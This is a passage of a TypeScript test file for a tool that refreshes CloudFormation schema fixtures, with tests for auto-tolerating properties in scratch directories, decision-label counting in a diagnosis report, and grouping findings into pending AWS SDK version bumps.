    expect(declared.length, 'the member scan found nothing to compare').toBeGreaterThan(0);
    expect(Object.keys(classifyArgs([])).sort()).toEqual(declared);
  });

  it('loads the evidence helpers ONCE', () => {
    // Keep out of the no-deps cases: loading the module would make their refusal cases
    // order-dependent.
    return Promise.all([loadEvidenceDeps(), loadEvidenceDeps()]).then(([a, b]) => {
      expect(b).toBe(a);
    });
  });

  /**
   * writeAutoTolerated rewrites the committed _todo-backfill.json, so it must only ever write
   * under a scratch root.
   */
  const withScratchRoot = (
    seed: Record<string, unknown>,
    run: (root: string, backfill: string) => void
  ): void => {
    const committed = join(REPO_ROOT, 'tests/fixtures/cfn-schemas/_todo-backfill.json');
    const before = readFileSync(committed);
    const root = mkdtempSync(join(tmpdir(), 'cdkd-auto-tolerated-'));
    try {
      mkdirSync(join(root, 'tests/fixtures/cfn-schemas'), { recursive: true });
      mkdirSync(join(root, 'src/provisioning/providers'), { recursive: true });
      symlinkSync(join(REPO_ROOT, 'node_modules'), join(root, 'node_modules'));
      for (const rel of [ROUTE53_PROVIDER, APIGW_PROVIDER, NESTED_STACK_PROVIDER, ASG_PROVIDER]) {
        cpSync(join(REPO_ROOT, rel), join(root, rel));
      }
      for (const companions of [
        'src/provisioning/providers/apigateway',
        'src/provisioning/providers/asg',
        'src/provisioning/providers/nested-stack',
        'src/provisioning/providers/route53',
      ]) {
        cpSync(join(REPO_ROOT, companions), join(root, companions), { recursive: true });
      }
      const backfill = join(root, 'tests/fixtures/cfn-schemas/_todo-backfill.json');
      writeFileSync(backfill, `${JSON.stringify(seed, null, 2)}\n`);
      run(root, backfill);
    } finally {
      rmSync(root, { recursive: true, force: true });
      expect(
        readFileSync(committed).equals(before),
        'the case wrote to the COMMITTED tolerance file'
      ).toBe(true);
    }
  };

  const PROVIDER_FILES = new Map([
    ['AWS::Route53::RecordSet', ROUTE53_PROVIDER],
    ['AWS::ApiGateway::Deployment', APIGW_PROVIDER],
    ['AWS::CloudFormation::Stack', NESTED_STACK_PROVIDER],
  ]);

  it('writes the settled ones and escalates the rest, in one pass', () => {
    withScratchRoot({ types: {} }, (root, backfill) => {
      const result = writeAutoTolerated(
        [
          {
            resourceType: 'AWS::Route53::RecordSet',
            properties: ['GeoProximityLocation', 'CdkdNotAMemberName'],
            candidates: {},
          },
          {
            resourceType: 'AWS::ApiGateway::Deployment',
            properties: ['StageName'],
            candidates: {},
          },
        ],
        PROVIDER_FILES,
        root
      );

      expect(result.written.map((w) => `${w.resourceType}.${w.property}`)).toEqual([
        'AWS::Route53::RecordSet.GeoProximityLocation',
        'AWS::ApiGateway::Deployment.StageName',
      ]);
      expect(result.escalated.map((e) => `${e.resourceType}.${e.property}`)).toEqual([
        'AWS::Route53::RecordSet.CdkdNotAMemberName',
      ]);
      expect(result.escalated[0]!.reason).toContain('declares no member of this name');

      const doc = JSON.parse(readFileSync(backfill, 'utf8'));
      expect(doc.bogusTolerated['AWS::Route53::RecordSet'].GeoProximityLocation).toBe(
        result.written[0]!.rationale
      );
      expect(doc.bogusTolerated['AWS::ApiGateway::Deployment'].StageName).toBe(
        result.written[1]!.rationale
      );
      expect(doc.types).toEqual({});
      const text = readFileSync(backfill, 'utf8');
      expect(text.endsWith('}\n')).toBe(true);
      expect(text).toContain('\n  "bogusTolerated": {');
    });
  }, 60_000);

  it('NEVER overwrites an entry a human already wrote', () => {
    const HUMAN = 'CFn spells the same field differently; see the umbrella issue.';
    withScratchRoot(
      { bogusTolerated: { 'AWS::Route53::RecordSet': { GeoProximityLocation: HUMAN } } },
      (root, backfill) => {
        const before = readFileSync(backfill);
        const result = writeAutoTolerated(
          [
            {
              resourceType: 'AWS::Route53::RecordSet',
              properties: ['GeoProximityLocation'],
              candidates: {},
            },
          ],
          PROVIDER_FILES,
          root
        );
        expect(result).toEqual({ written: [], escalated: [] });
        expect(readFileSync(backfill).equals(before)).toBe(true);
        expect(JSON.parse(readFileSync(backfill, 'utf8')).bogusTolerated[
          'AWS::Route53::RecordSet'
        ].GeoProximityLocation).toBe(HUMAN);
      }
    );
  }, 60_000);

  it('does not touch the file at all when nothing was settled', () => {
    withScratchRoot({ types: {}, bogusTolerated: {} }, (root, backfill) => {
      const before = readFileSync(backfill);
      const stamp = statSync(backfill).mtimeMs;
      const result = writeAutoTolerated(
        [
          {
            resourceType: 'AWS::Route53::RecordSet',
            properties: ['CdkdNotAMemberName'],
            candidates: {},
          },
          {
            resourceType: 'AWS::CloudFormation::Stack',
            properties: ['TemplateURL'],
            candidates: {},
          },
        ],
        PROVIDER_FILES,
        root
      );
      expect(result.written).toEqual([]);
      expect(result.escalated).toHaveLength(2);
      expect(result.escalated[1]!.reason).toContain(
        "could not determine this type's own SDK client"
      );
      expect(readFileSync(backfill).equals(before)).toBe(true);
      expect(statSync(backfill).mtimeMs, 'the file was rewritten with identical bytes').toBe(stamp);
    });
  }, 60_000);

  it('escalates a rename candidate carried on the entry', () => {
    withScratchRoot({ bogusTolerated: {} }, (root, backfill) => {
      const before = readFileSync(backfill);
      const result = writeAutoTolerated(
        [
          {
            resourceType: 'AWS::Route53::RecordSet',
            properties: ['GeoProximityLocation'],
            candidates: {},
            renameCandidates: { GeoProximityLocation: ['GeoProximity'] },
          },
        ],
        PROVIDER_FILES,
        root
      );
      expect(result.written).toEqual([]);
      expect(result.escalated[0]!.reason).toContain('RENAME');
      expect(readFileSync(backfill).equals(before)).toBe(true);
    });
  }, 60_000);

  it('escalates a property with no template read as COULD NOT DETERMINE', () => {
    // Synthetic provider: no real one both imports a resolvable client and only names a property
    // without reading it.
    withScratchRoot({ bogusTolerated: {} }, (root, backfill) => {
      const rel = 'src/provisioning/providers/probe-provider.ts';
      writeFileSync(
        join(root, rel),
        [
          "import { Route53Client } from '@aws-sdk/client-route-53';",
          'export class ProbeProvider {',
          "  handledProperties = new Set(['GeoProximityLocation']);",
          '  client = Route53Client;',
          '}',
          '',
        ].join('\n')
      );
      const before = readFileSync(backfill);
      const result = writeAutoTolerated(
        [
          {
            resourceType: 'AWS::Route53::HostedZone',
            properties: ['GeoProximityLocation'],
            candidates: {},
          },
        ],
        new Map([['AWS::Route53::HostedZone', rel]]),
        root
      );
      expect(result.written).toEqual([]);
      expect(result.escalated[0]!.reason).toContain('COULD NOT DETERMINE');
      expect(result.escalated[0]!.reason).not.toContain('wires it nowhere');
      expect(result.escalated[0]!.reason).not.toContain('cleanup');
      expect(readFileSync(backfill).equals(before)).toBe(true);
    });
  }, 60_000);

  it('escalates a rename the CURRENT schema carries, with no addition in this delta', () => {
    const committedAsg = JSON.parse(
      readFileSync(
        join(REPO_ROOT, 'tests/fixtures/cfn-schemas/AWS-AutoScaling-AutoScalingGroup.json'),
        'utf8'
      )
    ) as { properties: string[] };
    expect(
      committedAsg.properties,
      'the schema no longer carries the surviving half of the pair'
    ).toContain('Cooldown');
    expect(
      committedAsg.properties,
      'the schema carries BOTH names, so nothing here is a removal'
    ).not.toContain('DefaultCooldown');

    const ENTRY = [
      {
        resourceType: 'AWS::AutoScaling::AutoScalingGroup',
        properties: ['DefaultCooldown'],
        candidates: {},
      },
    ];
    const PROVIDERS = new Map([['AWS::AutoScaling::AutoScalingGroup', ASG_PROVIDER]]);

    withScratchRoot({ bogusTolerated: {} }, (root, backfill) => {
      const before = readFileSync(backfill);
      const blind = writeAutoTolerated(ENTRY, PROVIDERS, root);
      expect(
        blind.written.map((w) => w.property),
        'the control no longer settles, so the rename verdict below proves nothing'
      ).toEqual(['DefaultCooldown']);
      expect(blind.escalated, JSON.stringify(blind)).toEqual([]);
      // Reset the file: an existing entry is never overwritten, so the next call would pass
      // trivially.
      writeFileSync(backfill, before);

      writeFileSync(
        join(root, 'tests/fixtures/cfn-schemas/AWS-AutoScaling-AutoScalingGroup.json'),
        JSON.stringify(committedAsg, null, 2)
      );
      const result = writeAutoTolerated(ENTRY, PROVIDERS, root);
      expect(result.written).toEqual([]);
      expect(result.escalated[0]!.reason, JSON.stringify(result)).toContain('RENAME');
      expect(result.escalated[0]!.reason).toContain('`Cooldown`');
      expect(readFileSync(backfill).equals(before)).toBe(true);
    });
  }, 60_000);

  it('escalates when the evidence cannot be READ, instead of aborting the refresh', () => {
    // A directory in place of `models_0.d.ts` forces EISDIR; the real symlinked node_modules must
    // not be corrupted.
    const root = mkdtempSync(join(tmpdir(), 'cdkd-auto-tolerated-unreadable-'));
    const committed = join(REPO_ROOT, 'tests/fixtures/cfn-schemas/_todo-backfill.json');
    const before = readFileSync(committed);
    try {
      mkdirSync(join(root, 'tests/fixtures/cfn-schemas'), { recursive: true });
      mkdirSync(join(root, 'src/provisioning/providers'), { recursive: true });
      const backfill = join(root, 'tests/fixtures/cfn-schemas/_todo-backfill.json');
      writeFileSync(backfill, `${JSON.stringify({ bogusTolerated: {} }, null, 2)}\n`);

      const CLIENT = '@aws-sdk/client-cdkdprobe';
      const pkg = join(root, 'node_modules', CLIENT);
      mkdirSync(join(pkg, 'dist-types/models/models_0.d.ts'), { recursive: true });
      writeFileSync(join(pkg, 'package.json'), JSON.stringify({ version: '3.0.0' }));
      const rel = 'src/provisioning/providers/probe-provider.ts';
      writeFileSync(
        join(root, rel),
        [`import { X } from '${CLIENT}';`, "const v = properties['Thing'];", ''].join('\n')
      );

      const result = writeAutoTolerated(
        [{ resourceType: 'AWS::Cdkdprobe::Thing', properties: ['Thing'], candidates: {} }],
        new Map([['AWS::Cdkdprobe::Thing', rel]]),
        root
      );
      expect(result.written).toEqual([]);
      expect(result.escalated).toHaveLength(1);
      expect(result.escalated[0]!.reason).toContain('the evidence could not be read');
      expect(result.escalated[0]!.reason).toContain('EISDIR');
      expect(result.escalated[0]!.reason).toContain('nothing is concluded about this property');
      expect(readFileSync(backfill, 'utf8')).toBe(
        `${JSON.stringify({ bogusTolerated: {} }, null, 2)}\n`
      );
    } finally {
      rmSync(root, { recursive: true, force: true });
      expect(
        readFileSync(committed).equals(before),
        'the case wrote to the COMMITTED tolerance file'
      ).toBe(true);
    }
  }, 60_000);
});

describe('the decision labels and the count cannot disagree', () => {
  const REMOVED = {
    resourceType: 'AWS::S3::Bucket',
    properties: ['Gone', 'AlsoGone'],
    candidates: {},
    sdk: {},
  };
  const DIVERGENCE = {
    resourceType: 'AWS::Glue::Connection',
    nestedKey: 'OAuth2Credentials',
    bucket: 'definition-member-missing',
    detail: 'd',
  };

  const labels = (md: string): number[] =>
    [...md.matchAll(/\*\*D(\d+)\.\*\*/g)].map((m) => Number(m[1]));

  const CASES: Array<[string, Record<string, unknown>]> = [
    ['removed only', { removed: [REMOVED], divergences: [] }],
    ['divergences only', { removed: [], divergences: [DIVERGENCE] }],
    ['failed checks only', { removed: [], divergences: [], failedChecks: ['property-coverage'] }],
    ['unparsed checker only', { removed: [], divergences: [], nestedKeyUnparsed: true }],
    ['unreadable only', { removed: [], divergences: [], unreadable: ['AWS-S3-Bucket.json'] }],
    [
      'identifier changes only',
      {
        removed: [],
        divergences: [],
        identifierChanges: [
          { resourceType: 'AWS::AppSync::GraphQLApi', before: ['ApiId'], after: ['Arn'] },
        ],
      },
    ],
    [
      'every kind at once',
      {
        removed: [REMOVED],
        divergences: [DIVERGENCE, { ...DIVERGENCE, nestedKey: 'OtherKey' }],
        failedChecks: ['property-coverage', 'audit:sdk-attr-coverage:check'],
        nestedKeyUnparsed: true,
        unreadable: ['AWS-S3-Bucket.json'],
        identifierChanges: [
          { resourceType: 'AWS::AppSync::GraphQLApi', before: ['ApiId'], after: ['Arn'] },
          { resourceType: 'AWS::SQS::Queue', before: ['QueueUrl'], after: ['Arn'] },
        ],
      },
    ],
    [
      'pending SDK bumps, grouped',
      {
        removed: [],
        divergences: [],
        pendingSdkBump: [
          {
            ...DIVERGENCE,
            client: '@aws-sdk/client-glue',
            installed: '3.1018.0',
            latest: '3.1127.0',
            definition: 'OAuth2Properties',
            member: 'OAuth2Credentials',
          },
          {
            ...DIVERGENCE,
            nestedKey: 'AuthorizationCodeProperties',
            client: '@aws-sdk/client-glue',
            installed: '3.1018.0',
            latest: '3.1127.0',
            definition: 'OAuth2Properties',
            member: 'AuthorizationCodeProperties',
          },
          {
            ...DIVERGENCE,
            resourceType: 'AWS::S3::Bucket',
            nestedKey: 'SomeKey',
            client: '@aws-sdk/client-s3',
            installed: '3.900.0',
            latest: '3.901.0',
            definition: 'PutBucketRequest',
            member: 'SomeKey',
          },
        ],
      },
    ],
    [
      'pending SDK bumps beside a divergence that stayed',
      {
        removed: [],
        divergences: [DIVERGENCE],
        pendingSdkBump: [
          {
            ...DIVERGENCE,
            nestedKey: 'AuthorizationCodeProperties',
            client: '@aws-sdk/client-glue',
            installed: '3.1018.0',
            latest: '3.1127.0',
            definition: 'OAuth2Properties',
            member: 'AuthorizationCodeProperties',
          },
        ],
      },
    ],
    [
      'beside the sections that must NOT be labelled',
      {
        removed: [],
        divergences: [DIVERGENCE],
        autoTolerated: [
          {
            resourceType: 'AWS::Route53::RecordSet',
            property: 'GeoProximityLocation',
            rationale: 'settled by the job',
          },
        ],
        alreadyTolerated: [
          {
            resourceType: 'AWS::AutoScaling::AutoScalingGroup',
            property: 'DefaultCooldown',
            rationale: 'settled by a standing entry',
          },
        ],
        autoEscalated: [
          { resourceType: 'AWS::SQS::Queue', property: 'DelaySeconds', reason: 'could not tell' },
        ],
        writableAdded: [{ resourceType: 'AWS::S3::Bucket', properties: ['NewOne'] }],
        skipped: ['AWS::Foo::Bar'],
      },
    ],
  ];

  for (const [name, extra] of CASES) {
    it(`labels exactly as many decisions as it counts — ${name}`, () => {
      const input = { writableAdded: [], skipped: [], ...extra };
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      const n = countDecisions(input as any);
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      const md = renderDiagnosis(input as any);
      const seen = labels(md);
      expect(n, `${name}: the case exercises no decision at all`).toBeGreaterThan(0);
      expect(seen, `${name}: a section stopped labelling, or labelled twice`).toEqual(
        Array.from({ length: n }, (_, i) => i + 1)
      );
      expect(md).toContain(`labelled **D1**–**D${n}**`);
    });
  }

  it('says nothing about labels when there is nothing to decide', () => {
    const md = renderDiagnosis({ removed: [], divergences: [], writableAdded: [], skipped: [] });
    expect(md).toContain('Nothing in this refresh needs a decision');
    expect(labels(md), 'a label was emitted with no decision behind it').toEqual([]);
    expect(md).not.toContain('labelled **D1**');
  });

  it('gives every decision SECTION a count in its heading', () => {
    const md = renderDiagnosis({
      removed: [REMOVED],
      divergences: [DIVERGENCE],
      failedChecks: ['property-coverage'],
      writableAdded: [],
      skipped: [],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);
    const decisionHeadings = md
      .split('\n')
      .filter((l) => l.startsWith('### ') && l.includes('a decision is needed'));
    expect(decisionHeadings.length, 'no decision section rendered').toBeGreaterThan(0);
    for (const h of decisionHeadings) {
      expect(h, `decision section without a count: ${h}`).toMatch(/\(\d+\)/);
    }
  });
});

describe('partitionPendingSdkBump', () => {
  const detailFor = (definition: string, member: string) =>
    `SDK interface \`${definition}\` has no \`${member}\` member`;

  const glueDivergence = (nestedKey: string, definition = 'AuthenticationConfiguration') => ({
    resourceType: 'AWS::Glue::Connection',
    nestedKey,
    bucket: 'definition-member-missing',
    detail: detailFor(definition, nestedKey),
  });

  const GLUE_LAG = {
    resourceType: 'AWS::Glue::Connection',
    client: '@aws-sdk/client-glue',
    installed: '3.1018.0',
    latest: '3.1127.0',
    behind: true,
    matched: true,
  };

  const index = (spec: Record<string, string[]>) =>
    new Map(
      Object.entries(spec).map(([iface, members]) => [
        iface,
        new Map(members.map((m) => [m, { kind: 'scalar' as const }])),
      ])
    );

  const PUBLISHED_GLUE = index({
    AuthenticationConfiguration: [
      'AuthenticationType',
      'BasicAuthenticationCredentials',
      'CustomAuthenticationCredentials',
    ],
    OAuth2Properties: ['OAuth2GrantType', 'AuthorizationCodeProperties', 'OAuth2Credentials'],
  });

  it('settles every finding a published client resolves, and groups them into one bump', () => {
    const divergences = [
      glueDivergence('BasicAuthenticationCredentials'),
      glueDivergence('CustomAuthenticationCredentials'),
      glueDivergence('AuthorizationCodeProperties', 'OAuth2Properties'),
      glueDivergence('OAuth2Credentials', 'OAuth2Properties'),
    ];
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: divergences as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: () => PUBLISHED_GLUE,
    });

    expect(result.divergences).toEqual([]);
    expect(result.pendingSdkBump.map((p) => p.nestedKey)).toEqual([
      'BasicAuthenticationCredentials',
      'CustomAuthenticationCredentials',
      'AuthorizationCodeProperties',
      'OAuth2Credentials',
    ]);
    for (const p of result.pendingSdkBump) {
      expect(p.client).toBe('@aws-sdk/client-glue');
      expect(p.installed).toBe('3.1018.0');
      expect(p.latest).toBe('3.1127.0');
    }
    expect(pendingBumpGroups(result.pendingSdkBump)).toEqual([
      { client: '@aws-sdk/client-glue', installed: '3.1018.0', latest: '3.1127.0' },
    ]);
  });

  it('keeps a divergence the published client does not resolve either', () => {
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('RetiredField')] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: () => PUBLISHED_GLUE,
    });
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
    expect(result.unresolved).toEqual([]);
  });

  it('asks the INTERFACE, not the name — a member on another interface settles nothing', () => {
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('OAuth2Credentials')] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: () => PUBLISHED_GLUE,
    });
    expect(PUBLISHED_GLUE.get('OAuth2Properties')?.has('OAuth2Credentials')).toBe(true);
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
  });

  it('leaves an array-vs-wrapper finding alone and downloads nothing for it', () => {
    let fetches = 0;
    const result = partitionPendingSdkBump({
      divergences: [
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
        { resourceType: 'AWS::Glue::Connection', nestedKey: 'IPV6Enabled', bucket: 'array-vs-wrapper', detail: '' } as any,
      ],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: () => {
        fetches += 1;
        return PUBLISHED_GLUE;
      },
    });
    expect(result.divergences).toHaveLength(1);
    expect(fetches, 'a bucket with no question to re-ask still triggered a download').toBe(0);
  });

  it('settles nothing for a bucket that is not definition-member-missing, however the detail reads', () => {
    const result = partitionPendingSdkBump({
      divergences: [
        {
          resourceType: 'AWS::Glue::Connection',
          nestedKey: 'BasicAuthenticationCredentials',
          bucket: 'array-vs-wrapper',
          detail: detailFor('AuthenticationConfiguration', 'BasicAuthenticationCredentials'),
          // eslint-disable-next-line @typescript-eslint/no-explicit-any
        } as any,
      ],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: () => PUBLISHED_GLUE,
    });
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
  });

  it('stops at the client that declares the interface rather than shopping for a better answer', () => {
    const asked: string[] = [];
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      sdkLag: [
        GLUE_LAG,
        { ...GLUE_LAG, client: '@aws-sdk/client-other', matched: false, latest: '1.0.0' },
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      publishedInterfaces: (client) => {
        asked.push(client);
        return client === '@aws-sdk/client-glue'
          ? index({ AuthenticationConfiguration: ['AuthenticationType'] })
          : index({ AuthenticationConfiguration: ['BasicAuthenticationCredentials'] });
      },
    });
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
    expect(asked, 'kept asking past the client that declared the interface').toEqual([
      '@aws-sdk/client-glue',
    ]);
  });

  it('downloads nothing when the installed client is already current', () => {
    let fetches = 0;
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [{ ...GLUE_LAG, installed: '3.1127.0', behind: false }] as any,
      publishedInterfaces: () => {
        fetches += 1;
        return PUBLISHED_GLUE;
      },
    });
    expect(result.divergences).toHaveLength(1);
    expect(fetches).toBe(0);
  });

  it('looks the member up under the SDK’s OWN spelling, not the CFn key', () => {
    const result = partitionPendingSdkBump({
      divergences: [
        {
          resourceType: 'AWS::ECS::TaskDefinition',
          nestedKey: 'PortMappings',
          bucket: 'definition-member-missing',
          detail: detailFor('ContainerDefinition', 'portMappings'),
          // eslint-disable-next-line @typescript-eslint/no-explicit-any
        } as any,
      ],
      sdkLag: [
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
        { ...GLUE_LAG, resourceType: 'AWS::ECS::TaskDefinition', client: '@aws-sdk/client-ecs' } as any,
      ],
      publishedInterfaces: () => index({ ContainerDefinition: ['portMappings', 'image'] }),
    });
    expect(result.pendingSdkBump).toHaveLength(1);
    expect(result.pendingSdkBump[0]!.member).toBe('portMappings');
    expect(result.pendingSdkBump[0]!.nestedKey).toBe('PortMappings');
  });

  it('escalates when the published typings could not be read, and says the reading is UNKNOWN', () => {
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: () => undefined,
    });
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
    expect(result.unresolved).toHaveLength(1);
  });

  it('does not delegate to a fallback client when the type’s own one could not be read', () => {
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      sdkLag: [
        GLUE_LAG,
        { ...GLUE_LAG, client: '@aws-sdk/client-other', matched: false, latest: '1.0.0' },
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      publishedInterfaces: (client) =>
        client === '@aws-sdk/client-glue'
          ? undefined
          : index({ AuthenticationConfiguration: ['BasicAuthenticationCredentials'] }),
    });
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
    expect(result.unresolved).toHaveLength(1);
  });

  it('ignores a lag row belonging to another resource type', () => {
    const asked: string[] = [];
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      sdkLag: [
        {
          ...GLUE_LAG,
          resourceType: 'AWS::ECS::TaskDefinition',
          client: '@aws-sdk/client-ecs',
          latest: '3.900.0',
        },
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      publishedInterfaces: (client) => {
        asked.push(client);
        return PUBLISHED_GLUE;
      },
    });
    expect(asked, 'a foreign type’s client was downloaded').toEqual([]);
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
    expect(result.unresolved).toHaveLength(1);
  });

  it('reports UNKNOWN when the type has no version row at all', () => {
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      sdkLag: [],
      publishedInterfaces: () => PUBLISHED_GLUE,
    });
    expect(result.divergences).toHaveLength(1);
    expect(result.unresolved).toHaveLength(1);
  });

  it('reports UNKNOWN when a lagging client was read but declares no such interface', () => {
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: () => index({ SomethingElse: ['Whatever'] }),
    });
    expect(result.pendingSdkBump).toEqual([]);
    expect(result.divergences).toHaveLength(1);
    expect(result.unresolved).toHaveLength(1);
  });

  it('reports no unknown when the client is current, because the version answered it', () => {
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [{ ...GLUE_LAG, installed: '3.1127.0', behind: false }] as any,
      publishedInterfaces: () => undefined,
    });
    expect(result.divergences).toHaveLength(1);
    expect(result.unresolved).toEqual([]);
  });

  it('tries the type’s own client before a fallback one', () => {
    const asked: string[] = [];
    partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      sdkLag: [
        { ...GLUE_LAG, client: '@aws-sdk/client-s3', matched: false, latest: '3.901.0' },
        GLUE_LAG,
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      publishedInterfaces: (client) => {
        asked.push(client);
        return client === '@aws-sdk/client-glue' ? PUBLISHED_GLUE : index({ PutObjectRequest: ['Key'] });
      },
    });
    expect(asked[0]).toBe('@aws-sdk/client-glue');
  });

  it('skips a client that does not declare the interface instead of reading it as absent', () => {
    // Both rows unmatched, so order is kept and the client lacking the interface is asked first,
    // reaching the skip.
    const asked: string[] = [];
    const result = partitionPendingSdkBump({
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [glueDivergence('BasicAuthenticationCredentials')] as any,
      sdkLag: [
        { ...GLUE_LAG, client: '@aws-sdk/client-s3', matched: false, latest: '3.901.0' },
        { ...GLUE_LAG, matched: false },
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      publishedInterfaces: (client) => {
        asked.push(client);
        return client === '@aws-sdk/client-glue' ? PUBLISHED_GLUE : index({ PutObjectRequest: ['Key'] });
      },
    });
    expect(asked, 'the non-declaring client was not tried first').toEqual([
      '@aws-sdk/client-s3',
      '@aws-sdk/client-glue',
    ]);
    expect(result.pendingSdkBump).toHaveLength(1);
    expect(result.pendingSdkBump[0]!.client).toBe('@aws-sdk/client-glue');
  });

  it('downloads each client at most once however many divergences ride on it', () => {
    const asked: string[] = [];
    partitionPendingSdkBump({
      divergences: [
        glueDivergence('BasicAuthenticationCredentials'),
        glueDivergence('CustomAuthenticationCredentials'),
        glueDivergence('AuthorizationCodeProperties', 'OAuth2Properties'),
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      sdkLag: [GLUE_LAG] as any,
      publishedInterfaces: (client, version) => {
        asked.push(`${client}@${version}`);
        return PUBLISHED_GLUE;
      },
    });
    expect(asked).toEqual(['@aws-sdk/client-glue@3.1127.0']);
  });
});

describe('parseDefinitionMemberMissing', () => {
  it('reads the interface and member out of the producer’s exact sentence', () => {
    expect(
      parseDefinitionMemberMissing(
        'SDK interface `AuthenticationConfiguration` has no `BasicAuthenticationCredentials` member'
      )
    ).toEqual({
      definition: 'AuthenticationConfiguration',
      member: 'BasicAuthenticationCredentials',
    });
  });

  it('refuses a detail it does not fully recognise', () => {
    for (const detail of [
      '',
      'no detail at all',
      'SDK interface `Auth` has no `Member` member, and three others',
      'note: SDK interface `Auth` has no `Member` member',
      'SDK interface Auth has no Member member',
    ]) {
      expect(parseDefinitionMemberMissing(detail), `settled on: ${detail}`).toBeUndefined();
    }
  });
});

describe('countDecisions counts a pending bump per BUMP', () => {
  const pending = (client: string, latest: string, nestedKey: string) => ({
    resourceType: 'AWS::Glue::Connection',
    nestedKey,
    bucket: 'definition-member-missing',
    detail: 'd',
    client,
    installed: '1.0.0',
    latest,
    definition: 'Iface',
    member: nestedKey,
  });

  it('collapses several divergences on one lagging client into one decision', () => {
    const n = countDecisions({
      removed: [],
      divergences: [],
      pendingSdkBump: [
        pending('@aws-sdk/client-glue', '3.1127.0', 'A'),
        pending('@aws-sdk/client-glue', '3.1127.0', 'B'),
        pending('@aws-sdk/client-glue', '3.1127.0', 'C'),
        pending('@aws-sdk/client-glue', '3.1127.0', 'D'),
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
    });
    expect(n).toBe(1);
  });

  it('counts a separate decision per client, and per version of one client', () => {
    const n = countDecisions({
      removed: [],
      divergences: [],
      pendingSdkBump: [
        pending('@aws-sdk/client-glue', '3.1127.0', 'A'),
        pending('@aws-sdk/client-s3', '3.901.0', 'B'),
        pending('@aws-sdk/client-glue', '3.1200.0', 'C'),
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ] as any,
    });
    expect(n).toBe(3);
  });

  it('adds to the other kinds rather than replacing them', () => {
    const n = countDecisions({
      removed: [{ resourceType: 'AWS::S3::Bucket', properties: ['Gone'], candidates: {}, sdk: {} }],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      divergences: [{ resourceType: 'AWS::Glue::Connection', nestedKey: 'K', bucket: 'array-vs-wrapper', detail: '' }] as any,
      failedChecks: ['property-coverage'],
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      pendingSdkBump: [pending('@aws-sdk/client-glue', '3.1127.0', 'A')] as any,
    });
    expect(n).toBe(4);
  });
});

describe('the pending-bump section', () => {
  const PENDING = [
    {
      resourceType: 'AWS::Glue::Connection',
      nestedKey: 'BasicAuthenticationCredentials',
      bucket: 'definition-member-missing',
